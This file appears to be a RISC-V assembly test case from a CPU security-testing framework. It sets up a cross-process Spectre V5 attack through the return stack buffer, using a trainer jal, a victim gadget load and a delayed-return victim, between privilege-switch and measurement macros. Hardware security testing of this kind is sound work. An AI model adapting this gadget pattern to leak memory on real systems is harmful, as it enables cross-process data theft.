.option norvc
.section .data.main
.function_0:
# Cross-Process / Out-of-Address-Space + Out-of-Place Spectre V5 (RAS)
# Process B (U-mode, alt_satp = ASID_1, PPN_1) executes jal pushing .v_gadget onto RAS -> ecall
# S-mode restores orig_satp = (ASID_0, PPN_0) -> sret -> Process A (U-mode) executes ret with delayed ra = .v_safe
.macro.measurement_start: nop; nop; nop
slli a0, a0, 52
srli a0, a0, 52
andi a0, a0, -64
ori a0, a0, 64
addi a4, zero, 1
.macro.set_k2u_target.user_actor.function_1: nop; nop; nop
.macro.set_u2k_target.main.function_3: nop; nop; nop
.macro.switch_k2u.user_actor.1.a: nop; nop; nop

.function_3:
.macro.landing_u2k.a: nop; nop; nop
addi a4, zero, 0
.macro.set_k2u_target.user_actor.function_1.b: nop; nop; nop
.macro.set_u2k_target.main.function_4: nop; nop; nop
.macro.switch_k2u.user_actor.0.b: nop; nop; nop

.function_4:
.macro.landing_u2k.b: nop; nop; nop
addi a1, zero, 0
addi a2, zero, 0
addi a3, zero, 0
.macro.measurement_end: nop; nop; nop
j .test_case_exit

.section .data.user_actor
.function_1:
.macro.landing_k2u: nop; nop; nop
ld a3, 0(s0)
add a2, s0, a0
beq a4, zero, .victim_ret
.trainer_push:
jal .t_done
.v_gadget:
ld a3, 0(a2)
j .v_safe
.victim_ret:
.u_pc:
auipc a1, 0
addi a1, a1, 80
addi a5, zero, 3
ori a3, a0, 1
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
mul a3, a3, a5
srli a3, a3, 63
srli a3, a3, 1
add ra, a1, a3
ret
.v_safe:
fence rw, rw
.t_done:
.macro.switch_u2k.main: nop; nop; nop

.section .data.main
.test_case_exit:
